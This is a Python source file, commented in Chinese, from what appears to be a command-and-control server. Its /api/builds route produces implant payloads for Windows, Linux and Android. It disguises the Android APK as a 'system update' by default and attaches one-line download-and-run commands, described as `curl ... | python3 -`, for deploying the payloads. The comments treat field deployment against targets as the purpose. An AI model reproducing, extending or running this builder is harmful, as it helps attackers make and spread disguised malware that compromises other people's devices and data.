# -*- coding: utf-8 -*-
"""构建路由：/api/builds（cs / linux / apk 三轨）。"""
import base64
import hashlib
import hmac
import io
import ipaddress
import json
import os
import re
import select
import shutil
import socket
import struct
import threading
import time
import urllib.parse
import zipfile

from ...common import codec
from ...common.protocol import MSG_STREAM, envelope, now_ms
from .common import (BodyError, SERVER_DIR, _classify_payload, _confine,
                     _ct_eq, _int, _jsonable, _local_ips, _payload_sizes,
                     _tag8, _txt, _v2_caps_for, _v2_command_groups, _v2_commands)


class BuildRoutesMixin:
    def _route_builds(self, h, method, path, qs):
        srv = self.server

        if path == "/api/builds":
            if method == "GET":
                return h._send(200, {"builds": srv.store.list_builds()})
            body = h._body()
            # host 缺失时补配置里的默认域名，而不是让 BuildSpec 静默落到
            # 127.0.0.1。后者会生成一个只有本机能连的载荷——构建成功、
            # 文件也能跑，就是永远不上线，排查时最容易走错方向。
            if not (body.get("host") or "").strip():
                body["host"] = srv.cfg.get("default_payload_host") or ""
            reuse_err = self._apply_reuse_build(srv, body)
            if reuse_err:
                return h._send(404, {"error": reuse_err})
            lang = (body.get("lang") or "cs").lower()
            if lang == "cs":
                from ..cs_builder import build_cs
                body.setdefault("icon", "")
                body.setdefault("console", False)
                result = build_cs(srv, body)
                # 同名重新构建时撤掉上一次排下的删除定时器
                # 定时器只认路径不认文件身份，否则会误删刚生成的新产物。
                self.cancel_pending_for(result.get("name") or body.get("name") or "")
                # 之前漏了这一行：cs 分支直接 return，控制台拿到的响应里
                # 没有 download_url / oneliner，Windows 轨的「一行命令」
                # 永远不出现（Linux 轨有，Windows 没有，是个明显的不一致）。
                self._attach_oneliner(h, result, "windows", spec=body)
                return h._send(200, _jsonable(result))
            if lang == "apk":
                from ..android_builder import build_apk
                body.setdefault("pkg", "com.android.systemupdate")
                body.setdefault("label", "系统更新")
                result = build_apk(srv, body)
                self.cancel_pending_for(result.get("name") or body.get("name") or "")
                self._attach_oneliner(h, result, "android", spec=body)
                return h._send(200, _jsonable(result))
            if lang in ("linux", "sh", "elf"):
                # Linux 轨：产出单 .py（内嵌 lzma zipapp + 自落盘 stub）。
                # .pyz 无法被 `curl ... | python3 -` 管道执行，而「一行命令
                # 下载即运行」正是这条轨存在的唯一理由。
                from ..linux_builder import build_linux
                result = build_linux(srv, body)
                self.cancel_pending_for(result.get("name") or body.get("name") or "")
                self._attach_oneliner(h, result, "linux", spec=body)
                return h._send(200, _jsonable(result))
            # 曾经的兜底是 build_implant（Python 单文件/PyInstaller exe 轨）。
            # 那条轨要求目标机自带 python 或塞进 9MB 运行时，实战里没人选，
            # 已整体移除。这里改成明确报错，避免未知 lang 静默落到别的轨上
            # 产出一个后缀与预期不符的文件。
            return h._send(400, {"error": "未知 lang=%s，可选 cs / linux / apk"
                                          % lang})

    @staticmethod
    def _apply_reuse_build(srv, body):
        """F1：reuse_build=旧 build hex 或 name → 复用 build_id/build_token。"""
        rb = str(body.pop("reuse_build", "") or "").strip()
        if not rb:
            return ""
        rec = srv.store.get_build(rb.lower()) if len(rb) == 32 else None
        if rec is None:
            stem = os.path.splitext(os.path.basename(rb.replace("\\", "/")))[0]
            for b in srv.store.list_builds():
                if b.get("name") in (rb, stem):
                    rec = b
                    break
        if rec is None:
            return "reuse_build 不存在: %s" % rb
        try:
            meta = json.loads(rec.get("meta") or "{}")
            body["build_id"] = bytes.fromhex(str(rec.get("id") or ""))
            body["build_token"] = bytes.fromhex(str(meta.get("build_token") or ""))
            if len(body["build_id"]) != 16 or len(body["build_token"]) != 32:
                return "旧 build 身份字段长度非法"
        except Exception:
            return "旧 build 身份信息损坏"
        return ""
